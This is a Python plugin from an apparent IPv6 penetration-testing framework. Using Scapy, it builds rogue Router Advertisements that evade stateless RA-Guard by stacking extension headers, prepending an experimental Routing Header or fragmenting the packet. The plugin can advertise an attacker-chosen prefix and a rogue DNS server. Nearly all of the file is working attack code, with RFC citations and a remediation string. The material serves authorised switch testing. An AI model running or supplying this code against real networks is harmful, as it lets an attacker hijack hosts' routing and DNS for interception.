"""RA-Guard evasion via extension headers / fragmentation (survey 2.3).

Root cause: a stateless RA-Guard (RFC 6105) decides to drop a frame by finding the
ICMPv6 type (134 = RA) at a fixed offset. RFC 7113 shows this is defeatable: hide the
RA behind an extension-header chain so the type no longer sits where a naive filter
looks, or fragment the packet so the ICMPv6 header is not in the first fragment at all.
A compliant RA-Guard must walk the full header chain and drop incomplete first
fragments (RFC 7113); this module is how you prove whether a given switch actually does.

Technique matrix (RFC 7113 Sec 2 families, cross-checked against THC-IPv6 flood_router26
-H/-F/-D and the RFC 7045 / RFC 9098 extension-header-processing guidance):
  dstopt / double-dstopt / hbh  - conceal the RA behind one or more DestOpt/HBH headers.
  many-dstopt                   - a long DestOpt chain that pushes the RA past a guard's
                                  bounded header-parse depth (RFC 7113 Sec 2; RFC 9098
                                  Sec 3 on limited chain traversal).
  rh-hide                       - precede the RA with a Routing Header of an experimental/
                                  unrecognized type (253, RFC 4727; base Next-Header 43),
                                  an EH a type-at-fixed-offset guard commonly does not walk
                                  and may forward on (RFC 7045 "fail-open on unrecognized").
  frag / hbh-frag               - split so the first fragment does not carry the RA
                                  (RFC 7113; note ND MUST NOT be fragmented per RFC 6980,
                                  so a conformant guard drops these outright).

The offline oracle for this module (tests/test_raguard_evasion_matrix.py) decides the
attack-DEFINING structural property with no live target: for header-chain methods the IPv6
base Next-Header is an extension header (not 58/ICMPv6) so a fixed-offset guard cannot find
type 134 where it looks; for fragment methods the first fragment carries no type-134 byte
while the reassembled chain carries a valid RA. Whether a given switch is actually fooled is
a live consequence - efficacy stays not-provable-here until measured on the testbed.
"""
from __future__ import annotations

from scapy.layers.inet6 import (
    ICMPv6ND_RA,
    ICMPv6NDOptPrefixInfo,
    ICMPv6NDOptRDNSS,
    ICMPv6NDOptSrcLLAddr,
    IPv6,
    IPv6ExtHdrRouting,
    PadN,
)

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class RAGuardEvasion(AttackPlugin):
    id = "exthdr-raguard-evasion"
    name = "RA-Guard evasion (extension headers / fragmentation)"
    category = "exthdr"
    aliases = ("raguard-evasion", "raguard-bypass")
    description = (
        "Smuggle a rogue RA past a stateless RA-Guard by hiding it behind a Destination "
        "Options header or splitting it across fragments (RFC 7113)."
    )
    survey_ref = "2.3"
    rfc_refs = ("RFC 6105", "RFC 7113 Sec 2", "RFC 7045", "RFC 9098 Sec 3",
                "RFC 6980", "RFC 4727", "RFC 8200 Sec 4")
    efficacy = (
        "Only against a stateless RA-Guard that does not parse past extension headers or "
        "reassemble fragments (RFC 7113); an RFC 7113-compliant or stateful guard blocks it."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("method", "evasion technique", default="dstopt",
                         choices=["dstopt", "double-dstopt", "hbh", "many-dstopt",
                                  "rh-hide", "frag", "hbh-frag"]),
            PluginOption("eh_count", "DestOpt headers to stack for method=many-dstopt "
                         "(chain depth to exceed a bounded parser)", default=8, type=int),
            PluginOption("prefix", "prefix advertised by the smuggled RA (pref/len)",
                         default="2001:db8:dead:beef::/64"),
            PluginOption("lifetime", "router lifetime (s)", default=1800, type=int),
            PluginOption("rdnss", "optional rogue RDNSS IPv6 address in the smuggled RA",
                         default=None),
            PluginOption("fragsize", "bytes per fragment for method=frag; must exceed the "
                         "48-byte unfragmentable header so the RA lands in a later fragment",
                         default=64, type=int),
        ]

    def _ra_payload(self, ctx: AttackContext):
        src_mac = ctx.src_mac
        prefix, _, plen = ctx.opt("prefix", "2001:db8:dead:beef::/64").partition("/")
        plen = int(plen or 64)
        lifetime = int(ctx.opt("lifetime", 1800))
        ra = (ICMPv6ND_RA(routerlifetime=lifetime, prf=1, chlim=64)
              / ICMPv6NDOptPrefixInfo(prefixlen=plen, prefix=prefix, L=1, A=1,
                                      validlifetime=lifetime, preferredlifetime=lifetime))
        rdnss = ctx.opt("rdnss")
        if rdnss:
            ra /= ICMPv6NDOptRDNSS(lifetime=lifetime or 0, dns=[rdnss])
        return ra / ICMPv6NDOptSrcLLAddr(lladdr=src_mac)

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        src_ip = ctx.src_ip
        method = ctx.opt("method", "dstopt")
        ip = IPv6(src=src_ip, dst=wire.ALL_NODES, hlim=255)
        ra = self._ra_payload(ctx)
        # Filler extension headers that naive stateless RA-Guard implementations fail to walk.
        def dst_filler():
            return wire.dest_opts([PadN(optdata=b"\x00" * 6)])

        def hbh_filler():
            return wire.hop_by_hop([PadN(optdata=b"\x00" * 6)])

        if method in ("frag", "hbh-frag"):
            # fragment6 keeps the 48-byte IPv6+Fragment header in every piece and splits
            # only what follows; a fragSize at/under 48 cannot split and yields one intact
            # packet (no evasion), so clamp above it to force a real split.
            fragsize = max(56, int(ctx.opt("fragsize", 64)))
            inner = (ip / hbh_filler() / ra) if method == "hbh-frag" else (ip / dst_filler() / ra)
            frags = wire.fragment_chain(inner, fragsize=fragsize)
            return [wire.ether_for(wire.ALL_NODES, src_mac) / f for f in frags]

        eth = wire.ether_for(wire.ALL_NODES, src_mac)
        if method == "double-dstopt":
            return [eth / ip / dst_filler() / dst_filler() / ra]
        if method == "hbh":
            return [eth / ip / hbh_filler() / ra]
        if method == "many-dstopt":
            # Stack N DestOpt headers so the RA sits past a bounded parse depth (RFC 7113
            # Sec 2; RFC 9098 Sec 3). Clamp to >=2 so the method is meaningfully a chain.
            count = max(2, int(ctx.opt("eh_count", 8)))
            chain = ip
            for _ in range(count):
                chain = chain / dst_filler()
            return [eth / chain / ra]
        if method == "rh-hide":
            # Precede the RA with a Routing Header of an EXPERIMENTAL/unrecognized type
            # (253, RFC 4727/3692-style). Base Next-Header becomes 43; a guard that keys on
            # ICMPv6 at the fixed post-IPv6 offset, or that does not recognize this routing
            # type, may fail open and forward (RFC 7045). segleft=0 keeps the packet inert
            # on-path, and the RA round-trips intact for a non-conformant forwarder to act on.
            return [eth / ip / IPv6ExtHdrRouting(type=253, segleft=0, addresses=[]) / ra]
        return [eth / ip / dst_filler() / ra]

    def remediation(self) -> str:
        return (
            "Use an RA-Guard implementation that walks the ENTIRE extension-header chain "
            "with no bounded parse depth, fails CLOSED (drops) on an unrecognized extension "
            "header rather than forwarding (RFC 7045), and drops first fragments that do not "
            "contain the full upper-layer header (RFC 7113). Drop any fragmented ND message "
            "(RFC 6980) and overlapping fragments (RFC 5722). Prefer a stateful guard or "
            "SAVI (RFC 7513) that binds RA to authorized router ports."
        )
